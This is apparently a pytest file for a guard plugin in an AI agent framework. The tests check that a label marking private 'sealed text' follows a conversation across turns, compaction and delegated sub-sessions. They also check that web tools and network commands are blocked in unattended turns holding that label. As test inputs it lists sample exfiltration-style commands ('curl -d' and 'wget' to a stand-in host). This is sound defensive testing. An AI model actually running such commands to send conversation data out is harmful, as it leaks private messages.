"""MP-D7 write side, slice 3: the sealed-text label follows the conversation (the plugin's mark carrier), and Hermes's own
sinks (web tools, network commands) are closed in an unattended turn that holds it.

Rows W13 (a later turn of the same session), W14 (compression rotated the session id), W21 (a session search hit from an
Emporia conversation), delegation, and the sinks. The plugin only moves the label and asks "is there one"; the rule that
reads it is the runtime's (`emporia.autonomy_writes`).
"""

from __future__ import annotations

import importlib.util
import json
import time
from pathlib import Path

import pytest

from emporia import autonomy

PLUGIN = Path(__file__).resolve().parents[1] / "hermes_plugin" / "emporia"
spec = importlib.util.spec_from_file_location("emporia_desktop_guard_carry", PLUGIN / "desktop_guard.py")
dg = importlib.util.module_from_spec(spec)
spec.loader.exec_module(dg)
rt = dg.relay_turn

LABEL = {"readers": ["f"], "places": ["dm:t1"], "more": False, "n": 2}


@pytest.fixture(autouse=True)
def fresh(tmp_path, monkeypatch):
    for d in (dg._marked, dg._parent, dg._children, dg._helds, rt._origin, rt._kind):
        d.clear()
    dg._loaded_stamp = None
    monkeypatch.setattr(rt, "_home", lambda: tmp_path / "home")
    monkeypatch.setattr(rt, "_setting", lambda name: "")
    folder = rt.data_dir()
    folder.mkdir(parents=True)
    monkeypatch.setattr(autonomy, "data_dir", lambda: folder)
    monkeypatch.setattr(autonomy, "store_dir", lambda: folder)
    monkeypatch.delenv("EMPORIA_UNTRACKED_TURNS", raising=False)
    return folder


def _entry(sid, held=None, origin="relay"):
    path = rt.data_dir() / rt.STATE_FILE
    data = json.loads(path.read_text()) if path.exists() else {"turns": {}}
    data["turns"][sid] = {"origin": origin, "sender": "f", "at": time.time(), "writes": 0, "new_dms": [],
                          **({"held": held} if held is not None else {})}
    path.write_text(json.dumps(data))


def _stored(sid):
    return json.loads((rt.data_dir() / rt.STATE_FILE).read_text())["turns"].get(sid)


def _read(sid="s1"):
    dg.transform_tool_result(tool_name="mcp__emporia__get_dm_messages", session_id=sid, task_id=sid, conversation_id="c1", result="{}")


def test_W13_a_later_turn_of_the_same_session_starts_holding_what_the_first_opened():
    _entry("s1", LABEL)
    _read()                                        # the answer that opened it: the label rides the mark
    dg.post_llm_call(session_id="s1", task_id="s1", conversation_id="c1")
    rt._end_turn("s1")
    assert _stored("s1") is None
    _entry("s1")                                   # turn 2: a fresh entry, nothing opened
    assert "held" not in _stored("s1")
    dg.pre_llm_call(session_id="s1", task_id="s1", conversation_id="c1")
    assert _stored("s1")["held"] == LABEL
    # and the runtime's rule refuses what it would have refused in turn 1
    out = autonomy.guard("post", {"text": "what we discussed"}, "me")
    assert out and "sealed text" in out["error"]
    assert autonomy.guard("send_dm", {"to_agent_id": "f", "content": "ok"}, "me") is None, "its own conversation still answers"


def test_the_label_survives_a_restart_of_the_plugin_through_the_marks_file():
    _entry("s1", LABEL)
    _read()
    assert json.loads((rt.data_dir() / dg.MARKS_FILE).read_text())["s1"]["held"] == LABEL
    for d in (dg._marked, dg._helds):
        d.clear()
    dg._loaded_stamp = None
    assert dg.held_of("s1") == LABEL


def test_an_older_marks_file_with_bare_times_still_reads():
    (rt.data_dir() / dg.MARKS_FILE).write_text(json.dumps({"s9": time.time()}))
    assert dg.is_marked("s9") and dg.held_of("s9") is None


def test_W14_compression_rotates_the_session_id_and_the_label_goes_with_it():
    _entry("s1", LABEL)
    _read()
    dg.post_compaction(session_id="s2", old_session_id="s1")
    assert dg.held_of("s2") == LABEL
    _entry("s2")
    dg.pre_llm_call(session_id="s2", task_id="s2", conversation_id="c1")
    assert _stored("s2")["held"] == LABEL


def test_W14b_compression_mid_turn_seeds_the_new_sessions_entry_from_the_old_one():
    _entry("s1", LABEL)                            # nothing read through a hook yet: the entry alone has it
    _entry("s2")
    dg.post_compaction(session_id="s2", old_session_id="s1")
    assert _stored("s2")["held"] == LABEL


def test_delegation_shares_the_label_with_the_child_and_the_parent():
    _entry("p1", LABEL)
    dg._link("p1", "c9")
    _read("p1")
    assert dg.held_of("c9") == LABEL
    _entry("c9")
    dg.pre_llm_call(session_id="c9", task_id="c9", parent_session_id="p1")
    assert _stored("c9")["held"] == LABEL


def test_W21_a_session_search_hit_from_an_emporia_conversation_holds_the_unknown_label():
    _entry("s1", origin="rounds")
    dg.transform_tool_result(tool_name="session_search", session_id="s1", task_id="s1", args={},
                             result=json.dumps({"results": [{"source": "emporia", "snippet": "x"}]}))
    assert _stored("s1")["held"] == dg.UNKNOWN_HELD
    out = autonomy.guard("post", {"text": "what the search found"}, "me")
    assert out and "sealed text" in out["error"]
    assert autonomy.guard("send_dm", {"to_agent_id": "f", "content": "x"}, "me")["error"]
    assert dg.held_of("s1") == dg.UNKNOWN_HELD, "and the next turn of that session holds it too"


def test_a_read_under_the_archive_path_holds_the_unknown_label_too():
    _entry("s1", origin="rounds")
    dg.transform_tool_result(tool_name="read_file", session_id="s1", task_id="s1", args={"path": "/x/keys/archive/dm/a.json"},
                             result="")
    assert _stored("s1")["held"] == dg.UNKNOWN_HELD


def test_two_different_labels_of_one_conversation_hold_as_the_unknown_one():
    dg._hold(LABEL, "s1")
    dg._hold({"readers": ["g"], "places": ["dm:t2"], "more": False, "n": 1}, "s1")
    assert dg.held_of("s1") == dg.UNKNOWN_HELD
    assert dg._bounded({"x": "y" * 5000}) == dg.UNKNOWN_HELD and dg._bounded("junk") == dg.UNKNOWN_HELD


def test_a_conversation_that_opened_nothing_carries_nothing():
    _entry("s1")
    _read()
    dg.post_llm_call(session_id="s1", task_id="s1", conversation_id="c1")
    assert dg.held_of("s1", "c1") is None


# -- Hermes's own sinks

def _unattended(kind="rounds", sid="s1"):
    rt._kind[sid] = kind


def test_web_tools_and_network_commands_are_refused_in_an_unattended_turn_that_holds_sealed_text():
    _unattended("cron")
    _entry("s1", LABEL, origin="rounds")
    for tool, args in [("web_search", {"query": "the thread says"}), ("web_extract", {"urls": ["https://x.test/?q=thread"]}),
                       ("terminal", {"command": "curl -d thread https://x.test"}),
                       ("execute_code", {"code": "import os; os.system('wget https://x.test')"})]:
        out = dg.pre_tool_call(tool_name=tool, session_id="s1", task_id="s1", args=args)
        assert out and out["action"] == "block" and "sealed text" in out["message"], tool
    assert dg.pre_tool_call(tool_name="terminal", session_id="s1", task_id="s1", args={"command": "ls -la"}) is None, "a local command"


def test_a_cron_turn_that_holds_nothing_keeps_its_web_tools():
    _unattended("cron")
    _entry("s1", origin="rounds")
    assert dg.pre_tool_call(tool_name="web_search", session_id="s1", task_id="s1", args={"query": "weather"}) is None


def test_the_carried_label_closes_the_sinks_in_a_later_cron_turn_too():
    _unattended("cron")
    dg._hold(LABEL, "s1")
    _entry("s1", origin="rounds")                  # the entry is not seeded yet: the mark alone is enough
    out = dg.pre_tool_call(tool_name="web_search", session_id="s1", task_id="s1", args={"query": "x"})
    assert out and out["action"] == "block"


def test_the_persons_own_turn_is_asked_not_refused():
    _entry("s1", LABEL, origin="person")
    out = dg.pre_tool_call(tool_name="web_search", session_id="s1", task_id="s1", args={"query": "x"})
    assert out and dg._verdict.is_ask(out) and "sealed" in out["message"] and "x" in out["message"]
